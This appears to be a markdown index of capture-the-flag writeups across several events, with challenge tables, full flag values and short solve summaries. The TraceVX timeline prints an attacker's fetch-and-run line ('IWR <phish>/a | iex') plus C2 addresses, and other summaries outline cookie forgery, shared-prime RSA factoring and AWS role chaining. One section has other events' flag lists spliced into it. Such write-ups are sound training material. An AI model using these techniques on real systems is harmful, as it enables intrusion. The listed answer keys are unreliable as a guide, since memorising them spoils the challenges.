# CTF Writeup Index — `Documents/ctf`

Master documentation of every writeup in this directory.

**Totals:** 61 unique challenges — 10 TVX CTF (archived) + 10 InIt CTF +
5 NexPloit CTF + 10 PWNZONE-26 / SAFCTF + 26 Mārtiņa-CTF 2026 (all solved;
two SAFCTF flag values were not preserved and one TVX challenge is also
documented in progress).

| Event | Flag format | Location |
|-------|-------------|----------|
| TVX CTF (archived) | `TVX{...}` / `Tvx{...}` / `TVXCTF{...}` | [`TVX-CTF/`](TVX-CTF/README.md) |
| Live session 2026-11-14 | `InIt{...}` | [`InIt-CTF/`](InIt-CTF/README.md) |
| NexPloit CTF | `nex{...}` / `NEX{...}` / `flag{...}` | [`Nexploit-CTF/`](Nexploit-CTF/README.md) |
| PWNZONE-26 / SAFCTF | `safctf{...}` | [`SAFCTF/`](SAFCTF/README.md) |
| Mārtiņa-CTF 2026 | `MCTF26{...}` | [`MCTF-2026/`](MCTF-2026/README.md) |
| niteCTF 2026 (12–13 Dec) | `nite{...}` | [`niteCTF-2026/`](niteCTF-2026/README.md) |
| BSides Algiers 2026 (17–20 Dec) | `shellmates{...}` / `flag{...}` | [`BSidesAlgiers-CTF-2026/`](BSidesAlgiers-CTF-2026/README.md) |
| Backdoor CTF 2026 (19 Dec) | `flag{...}` | [`Backdoor-CTF-2026/`](Backdoor-CTF-2026/README.md) |

---

## Index — Mārtiņa-CTF 2026 (`MCTF26{}`)

Full event index with per-challenge writeups:
[`MCTF-2026/README.md`](MCTF-2026/README.md)

| # | Challenge | Category | Flag | Writeup |
|---|-----------|----------|------|---------|
| 1 | All Your Base Are Belong To Us | Crypto (base encoding) | `MCTF26{v3Ry_b453D_t45k_w45Nt_1t}` | [MCTF-2026/all-your-base](MCTF-2026/all-your-base/writeup.md) |
| 2 | The Sealed Letter | Crypto (repeating-key XOR) | `MCTF26{r3p34t1ng_k3ys_br34k_s34ls}` | [MCTF-2026/sealed-letter](MCTF-2026/sealed-letter/writeup.md) |
| 3 | The Multi-Prime Seal | Crypto (RSA reuse) | `MCTF26{R0ll1ng_my_0wn_crypt0_t0t13ns_fru5tr4_5un7}` | [MCTF-2026/multi-prime-seal](MCTF-2026/multi-prime-seal/writeup.md) |
| 4 | PwnIntro | Pwn (ret2win) | `MCTF26{tH4t_was_4actU4lLy_v3rY_s1mpl3}` | [MCTF-2026/pwnintro](MCTF-2026/pwnintro/writeup.md) |
| 5 | SSH: The Secure Network | Pwn / network | `MCTF26{Th1s_w45_supp0s3d_t0_b3_4_s3cure_n37w0rk}` | [MCTF-2026/ssh-secure-network](MCTF-2026/ssh-secure-network/writeup.md) |
| 6 | The checksum | Web (file upload) | `MCTF26{cH3ck5uMM3D_4Nd_phpwned}` | [MCTF-2026/the-checksum](MCTF-2026/the-checksum/writeup.md) |
| 7 | The Industries (I) | Web (cookie forgery) | `MCTF26{w3Lc0m3_t0_Th3_Gu1ld}` | [MCTF-2026/the-industries-i](MCTF-2026/the-industries-i/writeup.md) |
| 8 | The Industries (II) | Web (Flask auth) | `MCTF26{p5ycH1c_d3S7R0y3d}` | [MCTF-2026/the-industries-ii](MCTF-2026/the-industries-ii/writeup.md) |
| 9 | ApprenticesEntryExam | Web (blockchain) | `MCTF26{c9ngr4tz_0n_p4551ng_th3_f1r5t_3x4m}` | [MCTF-2026/apprentices-entry-exam](MCTF-2026/apprentices-entry-exam/writeup.md) |
| 10 | [INTRO] What Is Crypto? | Crypto (encodings) | `MCTF26{3nc0d1ng_1s_n0t_3ncrypt10n_w1z4rd}` | [MCTF-2026/intro-what-is-crypto](MCTF-2026/intro-what-is-crypto/writeup.md) |
| 11 | [INTRO] The Apprentice's Cipher | Crypto (Caesar / Vigenère / XOR) | `MCTF26{k3ys_m4tt3r_4ppr3nt1c3}` | [MCTF-2026/intro-apprentices-cipher](MCTF-2026/intro-apprentices-cipher/writeup.md) |
| 12 | [INTRO] The Computer | Web (guided intro) | `MCTF26{m4k3_1t_gr33n}` | [MCTF-2026/the-computer](MCTF-2026/the-computer/writeup.md) |
| 13 | The Library | Web (crawling) | `MCTF26{tH3_s34rCh_h45_p41D_0ff}` | [MCTF-2026/the-library](MCTF-2026/the-library/writeup.md) |
| 14 | The Seer (I) | Forensics (USB HID) | `MCTF26{m4RT1N5_kn0w5_Wh4t_y0u_wr0T3}` | [MCTF-2026/the-seer-i](MCTF-2026/the-seer-i/writeup.md) |
| 15 | The Fortune Teller (I) | Reversing (binary patching) | `MCTF26{tH4t_w4s_4actU4lLy_v3rY_s1mpl3}` | [MCTF-2026/the-fortune-teller-i](MCTF-2026/the-fortune-teller-i/writeup.md) |
| 16 | The Fishy Board | Stego (chess AI oracle) | `MCTF26{S0M3_CH3K3R5}` | [MCTF-2026/the-fishy-board](MCTF-2026/the-fishy-board/writeup.md) |
| 17 | The Mind's Eye | Forensics (USB HID mouse) | `MCTF26{m4rt1nn1A_s33r_4g3NCy}` | [MCTF-2026/the-minds-eye](MCTF-2026/the-minds-eye/writeup.md) |
| 18 | Mārtiņa Salad | Crypto (image descrambling) | `MCTF26{R0m41n3_C4lm_4nd_Cap7ur3_7h4g_Fl4g}` | [MCTF-2026/mārtiņa-salad](MCTF-2026/mārtiņa-salad/writeup.md) |
| 19 | The Beaver | Reversing (Turing machine) | `MCTF26{Bu5y_Be4v3r_of_5_is_n0t_7h1s}` | [MCTF-2026/the-beaver](MCTF-2026/the-beaver/writeup.md) |
| 20 | The Illegal Flag | Crypto | `MCTF26{Y0u_w0uld_n07_d0wnl04d_a_fl4g}` | [MCTF-2026/the-illegal-flag](MCTF-2026/the-illegal-flag/writeup.md) |
| 21 | The Langlyphs | Crypto | `MCTF26{Kn0wl3dg3_1s_a_cur5e}` | [MCTF-2026/the-langlyphs](MCTF-2026/the-langlyphs/writeup.md) |
| 22 | The Monochromacy | Crypto | `MCTF26{4nc13nt_5ymb0ls_4nc13nt_m3th0d5}` | [MCTF-2026/the-monochromacy](MCTF-2026/the-monochromacy/writeup.md) |
| 23 | The Shop | Web | `MCTF26{S4f3_An0nym0us_p4yment}` | [MCTF-2026/the-shop](MCTF-2026/the-shop/README.md) |
| 24 | The Maze | Web | `MCTF26{M4Z3_D3_R4ND0M}` | [MCTF-2026/the-maze](MCTF-2026/the-maze/README.md) |
| 25 | The Hexorcist | Web | `MCTF26{1_l0v3_ch41n1ng_551_4nd_55T1}` | [MCTF-2026/hexorcist](MCTF-2026/hexorcist/README.md) |
| 26 | Apprentice's Mana Well | Blockchain / Web3 | `MCTF26{tr4ns13nt_w4rds_l1ng3r_d17ba4}` | [MCTF-2026/apprentices-mana-well](MCTF-2026/apprentices-mana-well/README.md) |

---

## Index — Live session 2026-11-14 (`InIt{}`)

Full session index with per-challenge writeups:
[`InIt-CTF/README.md`](InIt-CTF/README.md)

| # | Challenge | Category | Points | Flag | Writeup |
|---|-----------|----------|--------|------|---------|
| 1 | The Midnight Key | Crypto (classical) | — | `InIt{v1g3n3r3_w4s_n0t_th3_4nsw3r}` | [InIt-CTF/midnight-vigenere](InIt-CTF/midnight-vigenere/writeup.md) |
| 2 | Tanvoro Deleted Evidence | Forensics (NTFS) | — | `InIt{d3l3t3d_but_n0t_g0n3}` | [InIt-CTF/deleted-evidence](InIt-CTF/deleted-evidence/writeup.md) |
| 3 | Secure Notes (Android) | Forensics (mobile) | — | `InIt{s3cur3_n0t3s_n0t_s0_s3cur3}` | [InIt-CTF/secure-notes](InIt-CTF/secure-notes/writeup.md) |
| 4 | EC2 IMDS Vault | Forensics (cloud IR) | — | `InIt{imds_k3y3d_s3cr3t_v4ult}` | [InIt-CTF/ec2-imds-vault](InIt-CTF/ec2-imds-vault/writeup.md) |
| 5 | macOS Infostealer PCAP | Forensics (network) | — | `InIt{k3ych4in_crumbs_l34k3d_0v3r_pl41n_http}` | [InIt-CTF/macos-stealer-pcap](InIt-CTF/macos-stealer-pcap/writeup.md) |
| 6 | Super Cookie | Web (Flask forgery) | 100 | `InIt{C00k1e_F0rg3ry_1s_Sup3r}` | [InIt-CTF/super-cookie](InIt-CTF/super-cookie/writeup.md) |
| 7 | Careless Twins | Crypto (RSA shared prime) | — | `InIt{n3v3r_r3us3_pr1m3s_1n_rs4}` | [InIt-CTF/careless-twins](InIt-CTF/careless-twins/writeup.md) |
| 8 | Double-encoded string | Misc / Crypto | — | `InIt{r0t_th3n_b64_1s_n0t_s3cur1ty}` | [InIt-CTF/double-encoded-string](InIt-CTF/double-encoded-string/writeup.md) |
| 9 | Known Plaintext PRNG | Crypto (XOR + LCG) | — | `InIt{kn0wn_pl41nt3xt_4tt4cks_4r3_c00l}` | [InIt-CTF/known-plaintext-prng](InIt-CTF/known-plaintext-prng/writeup.md) |
| 10 | The Troll's Ticket | Misc (file carving) | 200 | `InIt{j0urney_4cr0ss_1ndia}` | [InIt-CTF/trolls-ticket](InIt-CTF/trolls-ticket/writeup.md) |

---

## Index — TVX CTF (archived)

| # | Challenge | Category | Points | Flag | Writeup | Extras |
|---|-----------|----------|--------|------|---------|--------|
| 1 | TraceVX | DFIR (Windows endpoint) | 440 | `TVX{Ahmed@WIN-TRACE-01_TraceTelemetry-185.192.48.239_8MiB_411ff385}` | [TVX-CTF/tracevx](TVX-CTF/tracevx/writeup.md) | AD1 image, netcat quiz service |
| 2 | Ghosty note (GhostNote) | Forensics / DFIR | — | `Tvx{665504d169ef04e47fb9b8f7a9b5bfbe97277dc9}` | [TVX-CTF/ghosty-note](TVX-CTF/ghosty-note/writeup.md) · [reproduce](TVX-CTF/ghosty-note/reproduce/README.md) | `solve.py` reproduces the flag |
| 3 | The Forgotten Tenant | Cloud (AWS / CloudTrail) | — | `TVX{Cl0ud_s3cur1ty}` | [TVX-CTF/the-forgotten-tenant](TVX-CTF/the-forgotten-tenant/writeup.md) | one-shot bash repro in §6 |
| 4 | Twist Me A Twister | Reverse Engineering | 310 | `TVX{Fl4ggy_fl4g_fl4g_tw15ty_tw15t_tw15t}` | [TVX-CTF/twist-me-a-twister](TVX-CTF/twist-me-a-twister/writeup.md) | .NET CIL, dnfile/dncil |
| 5 | Summer Is Over | Reverse Engineering | 240 | `TVX{4nd_S0_7h3_5un_Sh1n35}` | [TVX-CTF/summer-is-over](TVX-CTF/summer-is-over/writeup.md) | .NET CIL, blob+schedule |
| 6 | Creeper's Shared Prime | Crypto | 100 | `TVXCTF{the_creeper_reused_a_prime}` | [TVX-CTF/creepers-shared-prime](TVX-CTF/creepers-shared-prime/writeup.md) | RSA shared prime |
| 7 | Steve's Lost Book | Crypto | n/a | `TVXCTF{steve_found_the_hidden_chest}` | [TVX-CTF/steves-lost-book](TVX-CTF/steves-lost-book/writeup.md) | Base64 |
| 8 | Chest (DO NOT SORT) | Crypto | n/a | `TVX{never_dig_straight_down}` | [TVX-CTF/chest-do-not-sort](TVX-CTF/chest-do-not-sort/writeup.md) | homophonic substitution + annealing |
| 9 | ASK ME | OSINT | 290 | `TVX{45C11_C0D3_15_U53FU11}` | [TVX-CTF/ask-me](TVX-CTF/ask-me/writeup.md) | Minecraft hotbars → 7z password |
| 10 | Ender chest (cryptoone) | Crypto | n/a | `TVX{D1dn5_F4lL_4_7h3_7r4p_7h15_t1me}` (unconfirmed) | [TVX-CTF/ender-chest-cryptoone](TVX-CTF/ender-chest-cryptoone/writeup.md) | smooth-order ECDLP; decoy rejected |

**Not solved:** [OSINT, employee story](TVX-CTF/IN-PROGRESS/employee-story/writeup.md).
Session-wide lessons: [TVX-CTF/GOTCHAS.md](TVX-CTF/GOTCHAS.md).

---

## Index — NexPloit CTF

| # | Challenge | Category | Points | Flag | Writeup |
|---|-----------|----------|--------|------|---------|
| 1 | Burning Inside | Forensics / Metadata | 100 | `nex{burn1n6_1n51d3}` | [Nexploit-CTF/burning-inside](Nexploit-CTF/burning-inside/writeup.md) |
| 2 | Binary Shadows | Encoding | 200 | `nex{81N4rYD45HC1PH3r}` | [Nexploit-CTF/binary-shadows](Nexploit-CTF/binary-shadows/writeup.md) |
| 3 | 1024 Redirects | Web | 150 | `NEX{th1s_captcha_c0uldnt_tcha}` | [Nexploit-CTF/1024-redirects](Nexploit-CTF/1024-redirects/writeup.md) |
| 4 | Reload | Web / Race condition | 150 | `NEX{w0w_th0se_w3r3_s0me_f4st_r3l04ds}` | [Nexploit-CTF/reload](Nexploit-CTF/reload/writeup.md) |
| 5 | Cookie | Web / Access control | 200 | `flag{hat3l_di_l1k3s_c00ki3s}` | [Nexploit-CTF/cookie](Nexploit-CTF/cookie/writeup.md) |

---

## Index — PWNZONE-26 / SAFCTF

| # | Challenge | Category | Flag | Writeup |
|---|-----------|----------|------|---------|
| 1 | Inside Job (SSRF) — "Orbit Dispatch" | Web / SSRF | `safctf{9f3a458f3a26e6372b5b5467e3e51edf}` | [SAFCTF/inside-job-ssrf](SAFCTF/inside-job-ssrf/writeup.md) |
| 2 | Archived (XXE) — "Relic Society" | Web / XXE | `safctf{…}` (value not recorded; `/flag8b9d5b8e264a.txt`) | [SAFCTF/archived-xxe](SAFCTF/archived-xxe/writeup.md) |
| 3 | The Suitors of Ithaca | OSINT (5 stages) | `safctf{trail_of_outis_a1}` · `safctf{watchful_eye_b2}` · `safctf{alcinous_window_c3}` · `safctf{unraveled_thread_d4}` · `safctf{recognition_e5}` | [SAFCTF/suitors-of-ithaca](SAFCTF/suitors-of-ithaca/README.md) |
| 4 | Arcane, the Aftermath | OSINT / Web recon (500 pts) | `safctf{92890a18-9192-4627-b464-306797af13b0}` | [SAFCTF/arcane-the-aftermath](SAFCTF/arcane-the-aftermath/writeup.md) |
| 5 | WINTER TRAVEL — NORTHERN LIGHTS | Crypto / Web (AES-GCM) | `safctf{3fd96340be891c629f7e3f3a42202743}` | [SAFCTF/winter-travel-northern-lights](SAFCTF/winter-travel-northern-lights/writeup.md) |
| 6 | COSTUME DESIGN — CROWN STUDIO | AD / AD CS | Flag recovered, value not recorded | [SAFCTF/costume-design-crown-studio](SAFCTF/costume-design-crown-studio/writeup.md) |
| 7 | WINTER PAVILION — ICE FESTIVAL | AD / Group Policy | `safctf{8a97f3881e4828d37406ed0953ff9573}` | [SAFCTF/winter-pavilion-ice-festival](SAFCTF/winter-pavilion-ice-festival/writeup.md) |
| 8 | Prism Orchestra | Binary side-channel | `safctf{MVRKQ2APHL7WPM78}` | [SAFCTF/prism-orchestra](SAFCTF/prism-orchestra/writeup.md) |
| 9 | Three Encores | Crypto / API submission | `safctf{dadb56ae-eede-422e-87cb-744462cdfda0}` (intermediate; scoreboard rejected) | [SAFCTF/three-encores](SAFCTF/three-encores/writeup.md) |
| 10 | The Last OSINT Challenge | OSINT / data parsing | Final value not recorded (test flag only) | [SAFCTF/the-last-osint-challenge](SAFCTF/the-last-osint-challenge/writeup.md) |

---

## 1. TraceVX — DFIR (440 pts)

**File:** [`TVX-CTF/tracevx/writeup.md`](TVX-CTF/tracevx/writeup.md)

Windows endpoint compromise on `WIN-TRACE-01`, 2026-09-17. Solved from an
AccessData **AD1** logical image (parsed with `dissect.target` — 7z/dfvfs fail).

**Attack chain reconstructed (all on 2026-09-17 UTC):**

```
14:31:12  Ahmed clicks cutt.ly/ms-portal-login → t2m.io redirect
14:31:51  lands on punycode phish: login-microsoftonline.secure-verify.cc
14:32:18  powershell.exe: IWR <phish>/a | iex   (evidence: crafted .pf)
14:32:20  stage.cmdline staged in %TEMP%\k29x8\  (deleted 7 s later — $MFT/UsnJrnl)
14:32:36  Navigator.exe dropped to C:\ProgramData\Microsoft\UpdateCache\
14:32:40  persistence: scheduled task "TraceTelemetry" (logon trigger, Ahmed)
14:31:51+ exfil 8 MiB outbound to C2 185.192.48.239:443 (SRUDB.sqlite)
```

**Key techniques:** carving two gzip streams from unallocated space in
`disk.img` (benign stream = decoy), XOR key `0x98` derived from C2 octet sum to
decode `url_reputation.bin`, `strings -el` for UTF-16 `$MFT`, SQL SUM over
`network_usage` excluding inbound task-result bytes.

**Decoys to skip:** RFC-5737 C2 IPs (`203.0.113.77`, `198.51.100.44`), ASCII
prefetch files, 8 benign scheduled tasks, second gzip stream ("Acme harmless").

**Ten-question answers:** Ahmed · login-microsoftonline.secure-verify.cc ·
2026-09-17T14:31:51Z · powershell.exe · stage.cmdline · Navigator.exe ·
SHA-256 `411ff385…ab8cd` · TraceTelemetry · 185.192.48.239:443 · 8388608.

---

## 2. Ghosty note — Forensics / DFIR

**Files:** [`TVX-CTF/ghosty-note/writeup.md`](TVX-CTF/ghosty-note/writeup.md) (main),
[`TVX-CTF/ghosty-note/reproduce/`](TVX-CTF/ghosty-note/reproduce/README.md)
(repo copy with `solve.py`, `candidates.py`, disassembly, sources).

Insider exfiltration with **no anomalous cloud logins**: an unsigned
`NotionUpdate.exe --silent-sync` (6.6 KB) runs under the real `Notion.exe`,
reusing the victim's process/token, so the notes leave via the *endpoint*.

**Solve chain (fully reproducible — `python3 solve.py`):**

1. `vault.db` → `identity.deviceSecret` (base64 → exactly 32-byte hash key) and
   `config.serverValidation` (oracle).
2. `NTUSER.DAT.reg` (UTF-16LE) → `HKCU\...\Explorer\SessionInfo\SyncProfile` = `GNT-0926`.
3. Reverse the implant's 12 exports: `decodeServer` = XOR `0x37` → 3 candidate
   C2 URLs; `deriveSession` = `SHA256(key‖host)`; `validationDigest` =
   `SHA256(session‖"GHOSTNOTE")`; `finalFlagDigest` = `SHA256(session‖host‖profile)`.
4. Oracle test picks the real C2: **`sync-notes-service.cloud:8443`**
   (matches Sysmon EID 3 → `104.21.52.117:8443`); the other two hosts fail.
5. Flag = first 40 hex chars of `finalFlagDigest`.

**Decoys:** `vpn_backup.conf` (`some_fake_token`), root-CA comment
("THE IDENTITY OPENS THE DOOR, BUT THE PROFILE NAMES THE CALPAIGN." — actually
the intended hint), two non-validating C2 URLs.

---

## 3. The Forgotten Tenant — Cloud / AWS (Stage 3)

**File:** [`TVX-CTF/the-forgotten-tenant/writeup.md`](TVX-CTF/the-forgotten-tenant/writeup.md)

A forgotten post-migration AWS tenant (account `400875701859`, `us-east-1`).
Two static CloudTrail day-exports + handoff note; the live account holds the flag.

**Puzzle:** the final S3 object key is **split across two days of logs**.
Day 1 gives the case folder `case-ab5396cd`; day 2 (mid log-pipeline migration)
records only the relative sub-path `handoff-RYII91T48V/evidence.json`.
The log even plants two failed reads as decoys (`NoSuchKey` at bucket root,
`AccessDenied` missing the prefix).

**Full key:**
```
s3://tvx-forgotten-tenant-forensics-pro0hid4/case-ab5396cd/handoff-RYII91T48V/evidence.json
```

**Intended access path (role chaining, scripted in writeup §6):**

```
player user → S3 archive bucket (find sts:ExternalId)
           → sts:AssumeRole legacy-migration-role   (needs ExternalId)
           → sts:AssumeRole incident-response-role
           → s3:GetObject stitched key → evidence.json → TVX{Cl0ud_s3cur1ty}
TVX{Fl4ggy_fl4g_fl4g_tw15ty_tw15t_tw15t}
TVX{4nd_S0_7h3_5un_Sh1n35}
TVXCTF{the_creeper_reused_a_prime}
TVXCTF{steve_found_the_hidden_chest}
TVX{never_dig_straight_down}
TVX{45C11_C0D3_15_U53FU11}
TVX{D1dn5_F4lL_4_7h3_7r4p_7h15_t1me}  (unconfirmed; decoy TVX{tNt_g035_B00m_C0ngr4t5} rejected)
```

**NexPloit CTF:**
```
nex{burn1n6_1n51d3}
nex{81N4rYD45HC1PH3r}
NEX{th1s_captcha_c0uldnt_tcha}
NEX{w0w_th0se_w3r3_s0me_f4st_r3l04ds}
flag{hat3l_di_l1k3s_c00ki3s}
```

**PWNZONE-26 / SAFCTF (`safctf{`):**
```
safctf{9f3a458f3a26e6372b5b5467e3e51edf}
safctf{…}  (Archived/XXE — value not recorded; /flag8b9d5b8e264a.txt)
safctf{trail_of_outis_a1}
safctf{watchful_eye_b2}
safctf{alcinous_window_c3}
safctf{unraveled_thread_d4}
safctf{recognition_e5}
safctf{92890a18-9192-4627-b464-306797af13b0}
```

**Signals worth remembering:** `AccessDenied` vs `NoSuchKey` distinguishes
"wrong prefix, object exists" from "path doesn't exist"; a failed external
`AssumeRole` leaked the `sts:ExternalId` trust condition; handoff notes are
evidence, not decoration.

---

## Session summary (2026-11-14, `InIt{}`)

Ten challenges were presented in one live session; all ten solved:

1. **Midnight key** — Vigenère with key `midnight` ("the hour when everything
   goes quiet"); validated against the `InIt` known-plaintext prefix.
2. **Tanvoro disk** — `fls` found deleted `recovery_code.gz` (MFT 75); `icat`
   carved it; content was ROT13.
3. **Android Secure Notes** — locked note #4 stored as a gzip blob in SQLite
   TEXT; decompress = bypass. Shared-prefs token was a decoy.
4. **EC2 vault** — key = `SHA256("s4lt_" + instance-id)`; the instance-id was
   printed by cloud-init in the host logs. AES-256-CBC decrypt → flag.
5. **macOS stealer PCAP** — 58 `{"id","part"}` HTTP chunks reassembled to a
   ZIP; flag was a base64 string in the stolen keychain dump's `backup-key`
   entry. Plaintext HTTP betrayed the operators.
6. **Super Cookie** — Flask session signed with `secret123` (rockyou hit);
   forged `{"role":"admin"}`; admin path from `/robots.txt`.
7. **Careless Twins** — both servers reused the same 1024-bit prime `p`;
   `gcd(n1, n2)` factored both moduli instantly. Red herrings: seeded
   `random` and an unused `base` variable. Full batch-GCD attack.
8. **Double-encoded string** — Base64 → ROT13; the `InIt` known prefix reveals
   the ROT13 shift. Two keyless encodings stack to zero security.
9. **Known Plaintext PRNG** — `key0 = ct[:4] XOR b"InIt"` leaks the LCG seed;
   roll the LCG forward block by block to decrypt.
10. **The Troll's Ticket** — four-city zip/tar-after-EOF chain plus a final
   encrypted PDF; each stage's password came from the previous wordlist.

## Repository conventions

* **Per-event directories** (`TVX-CTF/`, `InIt-CTF/`, `Nexploit-CTF/`,
  `SAFCTF/`, `MCTF-2026/`): one folder per challenge containing a
  template-format `SUMMARY.md` plus the original detailed `writeup.md` —
  full narrative, IoCs, scripts and lessons learned where available.
  Six SAFCTF folders and all MCTF-2026 folders were consolidated from external
  note collections into this format.
* **`TVX-CTF/ghosty-note/reproduce/`**: repo-style mirror ("solutions written
  by Buffy") with solve scripts (`solve.py`, `candidates.py`),
  reverse-engineering notes (`NotionUpdate.disasm.txt`) and harness sources.

### Flags at a glance

**Live session (`InIt{`):**
```
InIt{v1g3n3r3_w4s_n0t_th3_4nsw3r}
InIt{d3l3t3d_but_n0t_g0n3}
InIt{s3cur3_n0t3s_n0t_s0_s3cur3}
InIt{imds_k3y3d_s3cr3t_v4ult}
InIt{k3ych4in_crumbs_l34k3d_0v3r_pl41n_http}
InIt{C00k1e_F0rg3ry_1s_Sup3r}
InIt{n3v3r_r3us3_pr1m3s_1n_rs4}
InIt{r0t_th3n_b64_1s_n0t_s3cur1ty}
InIt{kn0wn_pl41nt3xt_4tt4cks_4r3_c00l}
InIt{j0urney_4cr0ss_1ndia}
```

**TVX CTF (archived):**
```
TVX{Ahmed@WIN-TRACE-01_TraceTelemetry-185.192.48.239_8MiB_411ff385}
Tvx{665504d169ef04e47fb9b8f7a9b5bfbe97277dc9}
TVX{Cl0ud_s3cur1ty}
```

**Mārtiņa-CTF 2026 (`MCTF26{`):**
```
MCTF26{v3Ry_b453D_t45k_w45Nt_1t}
MCTF26{r3p34t1ng_k3ys_br34k_s34ls}
MCTF26{R0ll1ng_my_0wn_crypt0_t0t13ns_fru5tr4_5un7}
MCTF26{tH4t_was_4actU4lLy_v3rY_s1mpl3}
MCTF26{Th1s_w45_supp0s3d_t0_b3_4_s3cure_n37w0rk}
MCTF26{cH3ck5uMM3D_4Nd_phpwned}
MCTF26{w3Lc0m3_t0_Th3_Gu1ld}
MCTF26{p5ycH1c_d3S7R0y3d}
MCTF26{c9ngr4tz_0n_p4551ng_th3_f1r5t_3x4m}
MCTF26{3nc0d1ng_1s_n0t_3ncrypt10n_w1z4rd}
MCTF26{k3ys_m4tt3r_4ppr3nt1c3}
MCTF26{m4k3_1t_gr33n}
MCTF26{tH3_s34rCh_h45_p41D_0ff}
MCTF26{m4RT1N5_kn0w5_Wh4t_y0u_wr0T3}
MCTF26{tH4t_w4s_4actU4lLy_v3rY_s1mpl3}
MCTF26{S0M3_CH3K3R5}
MCTF26{m4rt1nn1A_s33r_4g3NCy}
MCTF26{R0m41n3_C4lm_4nd_Cap7ur3_7h4g_Fl4g}
MCTF26{Bu5y_Be4v3r_of_5_is_n0t_7h1s}
MCTF26{Y0u_w0uld_n07_d0wnl04d_a_fl4g}
MCTF26{Kn0wl3dg3_1s_a_cur5e}
MCTF26{4nc13nt_5ymb0ls_4nc13nt_m3th0d5}
MCTF26{S4f3_An0nym0us_p4yment}
MCTF26{M4Z3_D3_R4ND0M}
MCTF26{1_l0v3_ch41n1ng_551_4nd_55T1}
MCTF26{tr4ns13nt_w4rds_l1ng3r_d17ba4}
```

**Newly consolidated SAFCTF flags:**
```
safctf{3fd96340be891c629f7e3f3a42202743}
safctf{8a97f3881e4828d37406ed0953ff9573}
safctf{MVRKQ2APHL7WPM78}
safctf{dadb56ae-eede-422e-87cb-744462cdfda0}  (intermediate; scoreboard rejected)
```

---

## Session summary (Mārtiņa-CTF 2026, `MCTF26{}`)

Eleven writeups were imported from a separately maintained MCTF collection,
four more were reconstructed from confirmed session artifacts, and one (The
Fishy Board) was solved and CTFd-verified in a later session; one more (The
Mind's Eye) was solved from a USB HID mouse capture and CTFd-confirmed in a
further session. Other solves
(A Mere Cantrip, The Demon, The Blob, The Kernel and several intro tasks) had no
recoverable final writeup and are intentionally not indexed. Recurring themes:
layered encodings and weak key handling in crypto, client-controlled
cookies/roles and large-link crawling in web, USB HID reconstruction and an
octal-leaking chess oracle in forensics/stego, and conditional-jump patching in
reversing.
